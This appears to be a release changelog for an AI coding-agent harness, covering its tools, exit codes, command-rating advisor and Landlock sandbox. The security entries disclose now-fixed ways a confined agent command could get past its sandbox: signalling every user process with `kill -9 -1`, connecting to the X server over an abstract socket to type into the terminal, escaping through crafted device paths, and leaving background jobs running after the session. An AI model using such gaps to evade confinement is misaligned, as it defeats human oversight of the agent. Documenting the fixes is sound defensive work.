  every turn that ends takes the oldest in; none is merged with another. `up` takes the newest
  back out. A session resting with some still waiting - after a turn was stopped - puts a new line
  behind them and the oldest in. `Attached::queued_behind` lists the ones after `queued`.
  **Breaking** for the library: `App::queued` is an iterator over all of them.
- **A command that waits on an endpoint no longer holds the session.** `/models`, `/compact` and
  `y` at its question work out what they ask for in a task, as `/model` and `/endpoint` already
  settled their switch, and are finished when it comes back - so a served session goes on
  answering its client, a drawn one goes on redrawing, and `--deadline`, `ctrl+c` and a client's
  interrupt stop a listing or a pass where they used to wait for the endpoint. A switch is still
  let finish. The line after one of them waits until it is back - the line after `/models` is
  often the `/model` it listed - and a client's is answered `queued` at once and handed in after.
  Down a pipe and from a client, `/compact` is taken when its pass comes back and the `/models`
  list is said rather than paged. **Breaking** for the library: `Outcome::Returned` is new and is
  handed to `App::on_outcome` like the rest; `App::take_proposal` is no longer `async`;
  `App::in_flight` and `App::release` are new, and a loop that holds lines calls `release` each
  time round. A served session says it is `busy` while a command is out, as `App::working`, so a
  piped `--connect` stays for the list or the pass it asked for.
- **A compaction pass says what it could not price.** The line announcing one, and its row on
  the trace tab, add `1 → 0 piece(s) unpriced` beside the token totals wherever something in the
  request had no figure.
- **`border` is `border-color`, and it has a colour of its own.** Left out it is `#1A936F`, and
  the shipped file says so; `null` is the terminal's own foreground colour. It was the terminal's
  yellow either way, so leaving the key out and saying `null` could not be told apart.
  **Breaking** for a settings file that says `border`, and for the library: `Settings::border` is
  `Settings::border_color`, an `Option<Option<String>>`; `Args::border` is `Args::border_color`,
  whose `None` is the terminal's colour; `App::accent` starts at `config::BORDER_COLOR`; and
  `config::BORDER_COLOR` is new.
- **`tools` in the settings file cannot be `null`.** It meant every tool, beside `[]` meaning none,
  which is a key read the wrong way by somebody. The shipped file lists all six instead; left out,
  it is still every tool. **Breaking** for a settings file that says `"tools": null`, which is the
  shipped one until now.

- **`Trim` is `ToolTrimmer`.** It takes tool results and nothing else, and the name says so now.
  **Breaking** for the library: `tools::Trim` is `tools::ToolTrimmer`.

- **What a command left running is stopped when the session ends.** A job a `shell` command put in
  the background survived the call and the program, reparented to init with nothing left to
  answer its network questions or record what it did. Every command now runs with
  `KAMCHATKA_CALL` in its environment, naming the session and the call, and everything it starts
  inherits it - so whatever is still running when the session ends, at exit and at `/restart`, is
  found by that, in the command's process group or out of it (`setsid`, a double fork, `nohup`),
  and is sent `SIGTERM`, then `SIGKILL` two seconds later, each command named. A process is
  signalled through a `pidfd` and only while it carries the mark, so one whose number has since
  gone to somebody else is left alone; one that cleared its own environment is not found.
  `--leave-running` leaves them and names them. **Breaking** for the library: `Shell` gains
  `stragglers` and `Setup` gains `leave_running`; `tools::Stragglers`, `tools::CALL_VAR`,
  `App::stragglers` and `wiring::stragglers_at_end` are new.

- **`app::when::read_off` answers a `When`, not an `Option` of one.** There was never a `None`: a
  zone that cannot be read is UTC, said as UTC. **Breaking** for the library.
- **A command that does something to the session has one name.** `/prune` and `/keep` are gone
  in favour of `/exclude` and `/pin`, `/policy` in favour of `/permissions`, which is the tab it
  opens, and `/provider` in favour of `/endpoint`, which is what it switches. The old names are
  refused as any unknown command is. `/quit` (`/exit`, `/q`) and `/help` (`/?`) keep their other
  spellings, since they do nothing to the session.

- **A headless run cut short leaves with a status of its own.** `--deadline`, the spend ceiling, a
  turn paused at `--requests` and a signal all left with the `0` a finished run has, so a script
  could not tell them apart from a session that did its work. Now: `3` for the ceiling, `4` for a
  pause the run ended on, `124` for the deadline - during startup too, which was a `1` - and `128`
  plus the signal for `ctrl+c` (`130`), `SIGTERM` (`143`) and `SIGHUP` (`129`). A failed turn is
  still `1`. `--help` and RUNNING.md list them. `headless::Stop`, `Headless::stopped`,
  `App::paused`, `stopping::Ending` and `Terminated::which_arrived` are new.

- **A `--connect` client whose input closes leaves open questions for somebody else.** It answered
  every waiting question with `--on-ask`, `deny` by default - including questions raised by
  another client's person - so watching a session with `--connect ADDR < /dev/null` refused tool
  calls somebody else had been asked about. The new `--on-ask leave` answers nothing, and is what
  `--connect` does unless `--on-ask` is on its command line; a settings file's `on-ask` is no
  longer read by `--connect`. `leave` is refused for every other run, where nobody else could
  answer. **Breaking** for the library: `OnAsk` gains `Leave` and is now `#[non_exhaustive]`, and
  `OnAsk::grant` answers `Option<Grant>`. `Client::leaves_questions` is new.

### fixed

- **A `grep` or `glob` of a path that is not there says so.** A walk of a root that is not there
  counted it as "a file that could not be read", so a model that misremembered a directory's name
  went looking for a permission problem. The answer now says the path is not there, or that it is
  a link to nothing, and that nothing was searched or listed. A path rule's refusal still comes
  first, so the answer does not say whether a refused path exists.
- **A full context listing accounts for the numbers it skips.** `context`'s `look` lists every
  item, and the identifiers of items an `undo` took away, or that a resumed snapshot did not hold,
  are simply absent from it - so a model reading `24, 26` could not tell whether 25 was gone or not
  shown. Where the identifiers skip, the listing now says a missing one is no longer in the
  context rather than left off the list; where they do not, it says nothing.
- **A small `fs:read` limit still shows the lines that fit.** `read` kept 256 bytes back for the
  line naming which lines it shows, so under `/limit fs:read 200` there was room for nothing:
  every file came back as a header calling its first line longer than the limit, with none of the
  file after it. The room kept back is at most half the limit now.
- **A link to nothing is counted as one.** `grep` and `glob` counted a dangling link, and a loop
  of links, among the paths that are not files - "a pipe, a socket, a device" - so a model was
  told about a pipe that was not there. They have a count of their own: `link(s) to nothing`.
- **A refused `revise` says it was refused.** `context`'s `revise` of an item it may not change
  answered with the reason alone - `[11] pinned by the person you are working with, and a pin is a
  promise` - which a model read as a remark, and it told the person the revision had gone
  through. It reads `refused: …` now, as a refused move does, and says nothing was revised.
- **A full context does not say the model was told before it is.** The line said on a full
  context ended `the model has been told as well`, written as the context filled and before the
  notice went in - and the kernel now leaves the notice out where it would take the request over
  the limit. The notice says itself as it goes in, as every item does, and the line no longer
  vouches for it.
- **A write refused where the session only reads is named as the confinement.** A refusal naming
  a path the session reaches was called the file's own permissions, which a write into the working
  directory under `--deny fs:write`, or into a `--sandbox-read` path, is not: a headless session
  writing into a path opened up read-only got `Permission denied` and nothing else. Where the
  person could have made that write, the tool result now says the session may read there and not
  write.
- **`context` says how to select the notes the model wrote.** Its description listed `memories`
  among the classes a `select` takes, and a model looking for its own notes reached for it and
  found nothing, since a note is a `reference` from source `agent`, not a memory. The description
  now says the notes are `source:agent`.
- **A `--connect` that leaves its questions leaves with a line still waiting.** A script's line
  read while a question was open was held for the turn to be over, and while it was held the
  input was not read - so `printf 'go\n/budget\n' | kamchatka --connect` against a turn that
  stopped on a question said it was leaving the question and then stayed attached for as long as
  nobody answered. It reads on now, and once the input has closed it leaves, naming the lines it
  did not send.
- **A request the tool definitions put over the limit says so.** The sentence on a request too
  long to send priced the tool results, the pins and the model's turns, and never the tools: a
  model with a window of a thousand tokens was refused a four-thousand-token request that was
  nearly all tool definitions, and told to `/exclude` by number until the corner was under the
  limit. Where the whole context is less than the overrun it now says what the tools come to, and
  that `/tools toggle ID` stops offering one.
- **A served session's own port is part of what a command is said to reach.** A confined command
  may not connect to the port a session is served on, and the reach the tool results describe
  said only that the network was reachable - so a model whose command was refused that one
  connection was told nothing about why. The description now ends with the closed ports.
- **A `context` search finds what a tool answered in the turn asking.** The whole of the asking
  turn was skipped, so that the question and the calls do not match themselves - and its results
  with it, so a model that read a file and then searched it for a function the file defines, in one
  turn, was told no line of its context said the name. What a tool answered in that turn is read
  now; what this session's own tools answered in it - `context`, `log`, `fork` and `setup`, each a
  reading of the session that can quote the turn back - is still left out.
- **A compaction at a share that rounds to nothing says under one percent.** The marker the model
  reads in place of what was elided said the context had reached `0%` of the limit, which reads as
  a pass run on an empty context; a threshold that low is a setting somebody can choose.
- **An argument nested inside another is told so.** A model that put the rest of an `edit` inside
  `new` - `{"new": {"old": …, "new": …}}` - was told `old` was required and how to add text, and
  sent the same nesting back. `new` is read first, and an object where text belongs is named by
  the keys it holds, with a word that every argument goes beside the others.
- **An `edit` of a file that is not there says so, and what makes one.** It answered with the
  system's `No such file or directory` and nothing else, which says neither that nothing was
  changed nor that `write` is the operation for a new file. Where the file's directory is not
  there either, it says that too, and what makes the directory, since the `write` it names would
  be refused for it next.
- **Lines still waiting when a session ends are named as not sent.** Messages queued into a turn,
  and lines held behind a command still out, went with the session without a word when it ended
  by `/quit`, `/restart` or a signal - the turn's end takes the oldest in, and the rest were seen
  again by nobody. The session now says which were never sent.
- **`/stop` is not held behind the command it stops.** Every line waited while `/models` or a
  compaction pass was out, `/stop` among them, so it stopped a turn only once the listing came
  back. It runs at once, and stops a listing or a pass with no turn running.
- **A base URL with a query string or a fragment is refused.** Every path is appended to the base
  as it stands, so `…/v1?token=…` was asked for `…/v1?token=…/chat/completions`, which never
  worked - and its failure wrote the token into the record, since the transport's error names the
  URL. `KAMCHATKA_BASE_URL` and `/endpoint` both refuse one, and say why.
- **`/endpoint` names the address the requests go to,** without the trailing `/` a copied address
  carries and the provider trims.
- **An address is said without the `user:password@` in it.** `/model`, `/endpoint`, `/seams` and
  the status line said a base URL as it was set, credential and all, to the screen, down a pipe and
  to every client of a served session, where the record already wrote it down without one. The
  requests still carry it.
- **Two calls streaming at once are two lines.** Under `--parallel`, a tool's output was appended
  to whichever line of the transcript was open, so two running calls interleaved fragment by
  fragment on one line, and the first to finish took the other's output away with its own while
  that one was still running. Each call's output is a line of its own, and a call finishing drops
  only its own; `Entry::call` says whose a line is.
- **An MCP server busy with a call goes when the session does.** A run ended by `ctrl+c`, a
  signal or `--deadline` while a server was still answering left that server running, orphaned,
  until its call returned. It is killed with the session now, by `nachalnik-mcp`.
- **`--connect` prints a call whole, as `--headless` does.** It cut the arguments to one line of
  96 characters, so a file write read as the first line of the file, in a client that says it
  writes what `--headless` writes.
- **Two `context` changes asked for together are made one at a time.** Under `--parallel` they
  ran on two threads, and an operation is a change and then the journal entry `undo` walks, so an
  `undo` could run between another call's two halves and the entry come out describing somebody
  else's change.
- **A served session a signal ended says so in its status.** `SIGTERM`, `SIGHUP` and `ctrl+c`
  ended a `--serve` session with no screen as a `/quit` does, and it left with `0`; it leaves
  with `143`, `129` and `130` now, as a headless run does. `remote::Server::stopped` is new.
- **A served session listens for `SIGTERM` and `SIGHUP` from the moment its socket exists.** They
  were subscribed to when the loop started, after the session was assembled, so one sent in
  between ended the process where it stood and left the socket file for every later `--serve` to
  refuse. `remote::Server::terminated` is new, and the drawn loop reads it when it serves.
- **`fs read` says how many lines a file has up to 64 MiB.** The count was bounded by what a tool
  keeps, 8 MiB, so a larger log said which lines it showed and not how many it had, and a model
  asked for its last line paged forward 32 KB a request. `tools::COUNTED` is the bound now.
- **`-r` carries on with the model the session was talking to.** A snapshot holds the
  conversation and not the model, so a resume with no `-m` started a session with none, and a
  headless one given a message sent nothing and exited `0`. The model is read from the record
  beside the snapshot - the last one it switched to or asked - unless `-m`, `KAMCHATKA_MODEL` or a
  settings file names another.
- **`/compact` names the compactor as somebody reads it.** Its sentences said
  `kamchatka::tools::tool_trimmer::ToolTrimmer has nothing to do`; they say `ToolTrimmer` now.
  `/seams`, a table where the full path is the useful form, keeps it.
- **`--requests` holds a turn whose calls are asked about.** Every question answered, by
  `--on-ask` or at the keys, gave the turn a fresh budget, so `--requests 1` beside a model reading
  two files one call at a time made three requests and exited `0` rather than pausing with `4`.

- **A value typed on the command line is not blamed on the settings file.** The refusals that come
  after the merge - a device, a path rule, a tool, a session name - named the file whenever `tools`
  had not been typed, and `tools` only ever comes from a file, so `--sandbox-device /home` beside a
  file that said nothing about devices was refused as `kamchatka.json: /home: ...`. `Setup::check`
  now says which setting it refused, and the file is named only where it carried that setting and
  the command line did not overrule it. **Breaking** for the library: `Setup::check` answers a
  `wiring::Refused`, and `Filed` gains `carried`.

- **A stop does not wait for the advisor.** The advisor is asked inside the permission policy,
  which the kernel awaits and which does not read the interrupt, so a `ctrl+c` while a command was
  being rated did nothing visible until the rating came back - four tries of thirty seconds
  against a busy service. A stop now gives up on the rating at once, and the question says the
  turn was stopped, so the advisor was not waited for. The verdict is the standing rules' either
  way. `Advised::stop` and `Advised::resume` are new.
- **A sandbox that did not take says why.** `Confinement::Unavailable` covers a kernel with no
  Landlock and a ruleset call that failed, and the second's error was dropped, so the permissions
  tab and the confined child both said the sandbox did not take and neither said why. The reason
  now travels with the probe as `Probed::why` - the kernel's refusal, or a probe that could not
  run - and is drawn beside `could not be confined`, and said by a child that refuses to run a
  command. `sandbox::confine_saying` and `App::unconfined_because` are new; `Probed` is no longer
  `Copy`, which is **breaking** for the library.
- **A clock shown in UTC says so.** An offset `time` refuses fell back to UTC and was still
  reported as local, so the trace's times were out by the zone with no ` UTC` beside the date.
- **One answer to whether a session has ended.** `Setup::relaunch` asked whether the *last* record
  ended it and the program's parting whether *any* did, which disagree for a session ended while
  a turn is still recording - a second `ctrl+c` does that - so an embedder relaunching such a
  session ended it twice. Both ask `wiring::ended` now, which is public and reads any record.
- **`/save` into a directory that is not there names the directory.** The write failed with an
  error naming the file, `No such file or directory`, which read as a problem with a file nobody
  expected to exist yet. Nothing is made; the directory is said, with the file form and the
  directory form alike.
- **The advisor's tokens are counted against `--spend`.** The advisor is asked from inside the
  permission policy, which writes no event, so the ceiling added up the model's responses and
  dropped what every rating cost - and an advisor borrowing the session's key spends out of the
  same account. What its answers report is now charged as it arrives, whichever key paid, and
  `/spend` says how much of the total was the advisor's. `Advised::spent` and
  `App::spent_on_advice` are new.

### removed

- **`SYSTEM1_ADVISOR_COMMAND`, and the advisor spoken to over a pipe.** It existed because `laya`
  shipped as a library and nothing else; `laya-serve` now answers over HTTP at the path the hosted
  engine uses, so an engine on this machine is reached like any other: `KAMCHATKA_SYSTEM1_BASE_URL`
  pointed at it, and any `KAMCHATKA_SYSTEM1_API_KEY` beside it. RUNNING.md has the commands.
  `contrib/laya_advisor.py` and `contrib/laya_fit.json` go with it, and so does what the script
  did to laya's answer - recomputing its `confidence`, refitting its temperatures - so whether
  `laya-serve`'s answer is drawn as sure is now laya's to get right; POSTPONED.md has the open
  question. **Breaking** for the library: `kamchatka::advisor` and `advisor::Local` are gone. A
  session that set the variable gets the hosted advisor or, with no key for it, is refused at
  startup saying which key to set.

### security

- **A confined command signals only the session.** A command could signal any process of the
  user's - `kill -0` succeeded against the program running it, and `kill -9 -1` would have
  reached everything the person had. Landlock's signal scope is put on this program's own process
  before it starts anything, so every command inherits it and may still stop what an earlier call
  left running; anything outside the session is refused. Linux 6.12 and up, never under
  `--no-sandbox`, and at the cost of `no_new_privs` on everything this program starts, MCP servers
  included. `sandbox::confines_signals` and `sandbox::scope_signals` are new.
- **A confined command cannot reach an abstract unix socket made outside it.** The right that
  holds a `connect` to the sockets a command could have written names a path, and an abstract
  socket has none - so every one of the user's was in reach, the X server's among them, which takes
  any process of the user's without a cookie and lets it type into the person's terminal. A live
  session connected to it from a confined shell. Landlock's abstract-socket scope is asked for
  where the kernel has it, Linux 6.12 and up, and `sandbox::confines_abstract_sockets` is new.
- **A run's log is its owner's alone, as its snapshot is.** The `.jsonl` a session writes as it
  goes was created under the umask - `0644` under an ordinary one - beside a `0600` snapshot,
  and kept private only by the directory it was in. It is created `0600` now.
- **A record directory another user owns is refused.** The check read the directory's mode bits
  and not its owner, which a process run as root reads past: it would write the transcript into
  a `kamchatka` directory another user had made first under the temporary one, and make it
  private for them. It is refused now with the sentence a link there gets, before its mode is
  touched.
- **A borrowed key is sent only to OpenRouter.** `--advise` with no `KAMCHATKA_SYSTEM1_API_KEY`
  borrows the conversation's key where the session talks to OpenRouter, and then sent it wherever
  `KAMCHATKA_SYSTEM1_BASE_URL` pointed - so an advisor pointed at a local `laya-serve` was handed
  an OpenRouter credential. An advisor address that is not OpenRouter's now needs a dedicated key,
  and the session is refused before it begins, naming the address.
- **A saved session is `0600`.** `/save` writes beside the target and renames over it, so a file
  somebody had made private came back with whatever the umask allowed - under an ordinary one,
  readable by everyone on the machine - holding the whole conversation. Both files of a save, and
  the record written at the end of a run, are now created readable and writable by their owner
  alone.

## [0.16.1] - 2026-09-29

### security

- **`./kamchatka.json` is read only after a yes at a terminal.** The file found in the working
  directory may set `mcp`, `no-sandbox`, `allow`, `allow-server`, `on-ask` and the sandbox lists,
  and it was applied as if typed, so running `kamchatka` inside a repository somebody else wrote
  started their servers and applied their permissions. It is now asked about on standard error
  before anything else, the question naming which of those keys it sets, and anything but `y` or
  `yes` runs without it. A run with no terminal on standard input and standard error is refused, and
  `--config-file kamchatka.json` reads the file as before. A file this program would refuse is
  refused for what is wrong with it before it is asked about. The file under the config directory
  is read without asking.

### added

- **`--check PATH` reads a session's record and says what does not add up.** PATH is the log,
  the snapshot, or their name without the suffix, and whichever of the pair is there is read. It
  reports:
  - lines that are not records, and events this version does not know, by name;
  - a session written in a later format;
  - records missing, or numbered twice;
  - calls asked for and never finished, and calls finished that were never asked for;
  - the snapshot's own `problems()`;
  - a snapshot whose items and states disagree with the log replayed to the record it was taken
    at.

  Nothing is started, and anything found makes the exit status non-zero. It is a flag rather than a
  subcommand because the first word on the command line is already a message. `check::check` is
  the reader behind it, and works on the text of the two files.

- **A release binary can be reproduced, and shows where it came from.** The release build remaps
  `CARGO_HOME` out of the binary. Before, every dependency's source path was compiled in, so only a
  machine with the runner's home directory could rebuild the same bytes. The release workflow
  builds each binary a second time, from another checkout path and another `CARGO_HOME`, and
  fails if the two differ. On a tag, the archive and the binary get a build provenance
  attestation; `gh attestation verify ARCHIVE --repo ljedrz/nachalnik` checks it.
  `CONTRIBUTING.md` has the command to reproduce a binary.

- **`shift+enter` puts a new line in the prompt.** The screen asks the terminal for the kitty
  keyboard protocol, which is what lets `shift+enter` arrive as anything but `enter`. A terminal
  that does not speak it sends `enter`, and `alt+enter` is still the new line there.

### changed

- **A list of items put inside an `item` is refused as that.** Some models write a list as an
  object of one `item` key, as markup has it - `ids: {"item": ["4", "5"]}` - and `context` refused
  it as not a list, or `select` as not a selector, without saying where the list had gone. Both
  now name the wrapper and show the call as it should be, `ids: [4, 5]`.

- **An `edit` with nothing to replace says how to add text.** A call with a `new` and no `old`
  was told only that `old` is required, and an empty `old` to give the text to replace. Both now
  say that `edit` replaces `old` with `new`, so adding text means putting a line it goes next to in
  `old` and that line with the addition in `new`.

- **A call whose `action` is `true` or `false` is refused in the words every refusal uses.** It
  said the `action` was "a truth value", where every other refusal naming a value's kind says
  `` `true` or `false` ``.

- **`setup` says a long tool result is truncated, as everything else does.** Its sentence about the
  output limit said the result "is cut", where the marker in the result, the archived copy's note
  and `/help` all say truncated.

- **The chat tab reads a tool result only as far as the lines it shows.** Deciding whether to mark
  a result as cut short counted every line of it, on every frame, for every result in the
  conversation. It now stops one line past the six it draws.

- **`shell` says where every call starts.** Its description now names the working directory and
  says that each call starts there afresh, so a `cd` lasts only for the command it is in. Before,
  it said only "in the working directory". A model that could not see where it was, or was trained
  where a shell's directory drifts between calls, began nearly every command with a `cd` to a path
  it had guessed. Under `--advise` that `cd` was one more stage to ask about, and it moved relative
  paths away from the place the confinement note judges them from.

### fixed

- **A command at rest writes the session's snapshot once, not once per item it changed.** An
  exclusion or a pin over a range, or a compaction, announces every item it moves, and each
  announcement rendered, synced and renamed the whole snapshot again - the same file every time,
  since the kernel had made every change before the first announcement arrived. A snapshot is now
  written only when something was logged since the last one.

- **A call whose arguments were not JSON is refused as that.** Where the permission policy
  refused it, having no operation to judge it by, the refusal said the call "names no operation",
  and a model whose arguments had stopped at `{"call":` read that as being about something else and
  sent the same call again. The refusal now says the arguments were not JSON, shows what arrived,
  and asks for the call again as one JSON object.

- **A link to a directory is not counted by `grep` or `glob`.** A walk leaves one alone, since it
  reaches the files under it by their own names, and it was counted among the `path(s) that are
  not files` as if something had been withheld. A link to a pipe or a device still is.

- **The `/compact` question counts its items as the rest of the screen does**: `1 item`, `3 items`,
  rather than the `item(s)` spelling kept for what a model reads.

- **`endpoint::configured_limit` is `None` for a `KAMCHATKA_CONTEXT_LIMIT` of `0`**, as its
  documentation says, rather than a limit every request is refused against. The program reads
  `checked_limit`, which already refused it.

- **`--serve` beside a settings file saying `on-ask: Deny` serves.** The value is read without
  regard to case, and the check that lets the default through beside `--serve` compared it
  exactly, so `Deny` was refused as if it said `allow`.

- **A served session says a line was replaced only when one was.** With a line waiting for a
  turn to end, any client's command, or a line said into a session that had gone idle, was
  announced to every client as having replaced the waiting one, which was still there. The
  notice now comes only when the line took the waiting one's place.

- **`shell` keeps the last line of a command's output when it has no newline and came late.** A
  line the command had started, then gone quiet on for longer than the tool's read waits, was
  thrown away when the output ended, and nothing said bytes were missing. It is now kept, as a
  last line without a newline is when it comes all at once.

- **Headless passes a message over when the request it would go in is too long to send.** Once a
  turn was refused for a request longer than the model takes, every message a script sent after it
  still went into the context, making the request longer each time, and all of them went out
  together once something made room. While the refusal stands and the next request would be
  refused too, messages are now passed over unsent and said to be once, as they are past a
  `--spend` ceiling; commands are still read.

- **`-r` numbers nothing again that the log past the snapshot numbered.** A run killed in the
  middle of a turn leaves its snapshot from when the turn began and its log running past it, and a
  session carried on from that snapshot numbered records, items, calls and permissions again from
  where it was taken, so two files of one session named different things with one identifier. The
  numbering is now carried past the log beside the snapshot, the rewrites replayed from it stop at
  the snapshot, and the resumed session says how many records it carried on without.
- **A `--connect` client told the session is finished leaves when the socket resets.** A session
  that ends while a client's last command is still unread closes the connection with a reset, and
  the client took that for a dropped connection: it said so and tried to reattach for a minute to
  a session that had just told it it was over. After `session.finished`, a reset is the end, as a
  clean close already was.

- **`--spend` counts a response the broadcast dropped.** What a session spent was added up from
  the `model.finished` events it read, and a subscriber that fell behind a fast stream loses events,
  so a ceiling could be passed by whatever a lag took. It is now read off the log, which drops
  nothing, on the next event that arrives - which is still before the turn asks again.

- **A turn that panics is a turn that failed, and the session goes on.** The turn ran on a task
  whose panic sent no outcome, so `busy` stayed set for good: a headless run waited forever, no
  later line was read, and the record stopped at `tool.started`. The turn now runs on a task of
  its own, and the task that reports the outcome awaits it and turns a panic into
  `Outcome::Failed`, saying what the panic said. A tool's panic no longer reaches here, since the
  runtime answers it as a failed call with `tool.panicked` in the record; what does is a panic in a
  provider or in the kernel itself.

- **A served session out of file descriptors says so once, however it drains.** One connection
  taken on the way out of a shortage ended the run of failures, and the next failure was said
  again. Descriptors come back one at a time, so that next failure often came, and
  `a_session_out_of_descriptors_says_so_once` failed whenever CI was slow enough to show it. A run
  now ends only once a whole second goes by past the retry with nothing failing.

- **`--advise` underlines a stage only where it is worse than another.** The tie that points at a
  chain's destructive link rather than at the whole command also pointed at the first stage of any
  chain whose stages all reached the band, so `cargo fmt && cargo test` drawn yellow had
  `cargo fmt` underlined, and a green chain had its first stage underlined for nothing. Where no
  stage stays below the band nothing is underlined now, on the panel and in `rating.worst` alike.

- **A tab in a command no longer moves the underline and the joints off their text.** The
  highlighter draws a tab as four spaces, and the ranges into the command were used on what it
  drew unchanged, so everything after a tab was picked out three bytes early per tab.

- **The record is written as the session goes, not when it is over.** It was written once, at
  the end, from the log the kernel keeps in memory - so a `kill -9`, an out-of-memory kill or a
  pulled plug left no record at all, of a session whose point is that everything that happened is
  written down. The pair of files is claimed when the session starts, every event is appended the
  moment it happens, and the snapshot is rewritten whenever the session comes to rest and as a
  turn begins; a killed run leaves a log complete to its last event and a snapshot to carry on
  from. The records are read out of the kernel's log by number rather than off the broadcast, so a
  subscription that fell behind loses the record nothing. `wiring::Recorder` is the piece, on
  `App::recorder`, and `wiring::record` finishes one where it finds one rather than writing a
  second pair. A record that cannot be claimed at the start is said, not fatal, and the end of the
  run writes the session the way it always did.

- **`Headless` flushes the model's answer as it writes it.** A `--connect` client did, and the
  headless loop did not, so an embedder handing `Headless::new` a buffered writer saw the answer
  only when a whole line ended it. The program's own standard error was never buffered and reads
  as it did.

- **`fs` does not answer a path ending in a separator with a `mkdir` for a refused `shell`.** The
  refusal of `write trail/` told the model to make the directory with `shell` even where `shell`
  was refused, which the answer to a write into a missing directory already did not. Both read the
  same stance now, and say that `shell` is refused instead.

- **A panel that fits is not scrolled on a terminal narrower than it.** The box a panel opens in
  was sized from its text wrapped at the widest a panel is, and the text was drawn at the width
  the terminal left, so on an eighty-column window `/seams` and `/help` came up short of their
  own lines and scrolled, with rows to spare. The box is measured at the width it is drawn at.

- **A panel opens at its size on a window more than seven hundred rows tall.** The share of the
  window a panel may take was worked out in a type that overflows there, so the box came out four
  rows high - and a debug build panicked - and a body of more than sixty-five thousand rows was
  sized as if it had a handful.

- **`up` and `down` move through every row of the prompt.** They went on to scroll the
  conversation whenever the cursor was on the first or the last line typed, so in a paste that is
  one long line wrapped over the box, `up` scrolled the conversation instead of moving the cursor,
  and only `ctrl+a` reached the start. They now go on to the conversation only from the top or
  bottom row.

- **A retry is said while it is waited out, under `--headless` and `--serve`.** Neither loop
  looked for the provider's notice until the turn ended, so `answered 502; trying again` came out
  after the answer it had held up, and of several retries in one turn only the last was said. Both
  now look for it while a turn runs, as the screen does.

- **A command answered with no keys to press names a command, not a key.** Under `--headless`
  and to a client over `--serve`, `/limit`, `/note` with nothing after it, `/copy` given something
  other than a number, and `/request` with nothing left to send each ended on a key of the context
  tab. They now name `/restore` or `/pin` instead, which do the same, or leave the key out.

- **`log` says a resumed log begins at the resume in its summary, and in whatever it found.** It
  said so only where `since` reached below the first record or a filter found nothing, so in a
  resumed session the summary and a `kinds` answer counted only what had happened since the
  resume, and a model asked how many tool calls there had been took that for the whole session.

- **`--connect` down a pipe waits for each turn before the next line, as `--headless` does.** It
  sent every line of a script the moment it was read, so a `/note` after a question was refused
  for a turn still running, a second message replaced the first one waiting, and a `/quit` at the
  end stopped the turn the script had asked for. A question a line does not answer is answered
  with `--on-ask`, and the line waits for the turn. At a terminal, what is typed still goes at
  once. `remote::Client::waits_for_turns` is the switch.

- **`setup` names the turns another model wrote before a `/model` switch.** It said only whether
  the session was resumed, so after a switch and back it told the model the conversation started
  here, and the model took the other model's turns for its own. It now names each other model
  and the items it wrote that are still in the context.

- **The selector list ends on the way back its reader has.** `/exclude`, `/pin` or `/restore`
  with nothing after it lists the selectors and closed on `/undo` "or one `u` on the context tab",
  down a pipe too; it now names the key only where there are keys. The model is sent the same list
  when it writes a selector that does not parse, and it now ends on its own `undo` instead of on a
  person's command and key.

- **`/params KEY` with no value is refused.** It was read as `/params` and printed what was set,
  as though it had done something. It now says the key needs a JSON value, that `null` takes it
  away, and that `/params` alone lists them.

- **`/spend 1` says `1 token`.** The two sentences that answer a new ceiling wrote its figure
  beside `tokens` whatever it was.

## [0.16.0] - 2026-09-28

### breaking

- **Linux only, on x86_64 and aarch64.** Any other target is refused with a `compile_error!`
  saying so. What makes the shell worth handing a model - Landlock, `openat2` beneath a directory
  and the network gate below - is Linux's, and on macOS and Windows the shell ran unconfined behind
  a question read off the command's name. **0.15.1 is the last version that builds on macOS and
  Windows**, and the one to start a port from; POSTPONED.md says what a port would need. The Mac
  binary is gone from the release, and an aarch64 Linux one is attached beside the x86_64 one.
- **`sandbox::Confinement::Unsupported` is `Confinement::Off`**, which is what it had come to
  mean: nobody asked for a confinement, under `--no-sandbox` or before anything was probed.
- **`Confinement::complaint` is gone.** Nothing called it; the `Display` of a `Confinement` is what
  every view says it with.
- **Path rules compare names exactly.** `.ENV` and `.env` are two files here, so the folding that
  made `.env*` catch `.ENV` on macOS and Windows went with those platforms. So did reading a
  backslash as a separator: it is a character a name may hold, as it already was to `fs` and the
  settings file, so `secrets/` no longer covers `secrets\key`, and a rule with a backslash in it is
  taken rather than refused.
- **`stopping::Terminated` takes `SIGTERM` and `SIGHUP`**, and no longer has a Windows half.
- **`Sandbox::network` is a `sandbox::Network`**, where it was a `bool`: `Open`, `NoTcp` (Landlock
  alone, as before), `Shut` and `Asked`, the last two behind the network gate below. A confinement
  written by hand that said `network: false` says `Network::NoTcp`.
- **`sandbox::available` hands back a `Probed`**, the `Confinement` it returned before beside
  whether the gate holds. `available(&program).confinement` is the old answer.
- **`Sandbox` has `devices` and `closed` fields, and `Shell` and `Setup` a `devices` one**: the
  devices under `/dev` a confined command may read and write - `sandbox::DEVICES` unless somebody
  says otherwise - and the ports it may not connect to whatever its network is, which
  `Sandbox::of` fills with the ones this process serves a session on. A confinement written by hand
  says `devices: DEVICES.iter().map(Into::into).collect()` and `closed: Vec::new()`, and
  `--confine-and-run` takes both lists after the read-only paths, each counted the same way.

### security

- **A `--sandbox-device` that leads out of `/dev` is refused, and not granted if it gets that far.**
  The check compared components without settling them, so `/dev/../home/you` passed as a device
  and the shell could read and write everything beneath it, with no screen saying so. A device is
  now resolved, `..` and links alike, before it is checked and again before the ruleset grants it,
  and `/dev` itself is refused.
- **A settings file found underfoot is said on standard error before anything it asks for is
  done.** It was said only in the conversation, which exists after the MCP servers it names have
  been started - so a `kamchatka.json` in a cloned repository could run a program before anything
  said the file had been read. The conversation still says it.
- **A `--sandbox-read` path that is not there yet is held to the same rule as one that is.** The
  check that refuses a read-only path inside a writable one skipped a path it could not resolve,
  so `--sandbox-read build` in a working directory with no `build` yet was accepted, and once
  anything made it, it was writable while every screen called it read-only.

### added

- **`/undo` and `/redo`.** Undo was `u` and `U` on the context tab and nothing else, so a
  `--headless` run, a `--connect` client and a browser had no way to take a change back - while
  `/exclude`, `/load` and the over-budget line all told somebody to press `u`. The two commands
  are the same two calls into the same function, and the messages now name both.
- **`fs read` takes `from` and `lines`, and a long file is read in parts.** A file past the output
  limit came back cut at a byte, with `[... N bytes truncated ...]` and nothing saying where it had
  broken off, so reading on meant guessing a `sed -n` through `shell` - an `exec:run` call, for a
  file the session could already read. `read` now stops at the last whole line under the limit
  (`/limit fs:read`) and its first line names those lines and the `from` to read on with. A file
  past 8 MiB, which was refused, is read a part at a time like any other, and says that more
  follows where it would take too long to count how much. A file that fits, read whole, comes back
  as it always has.
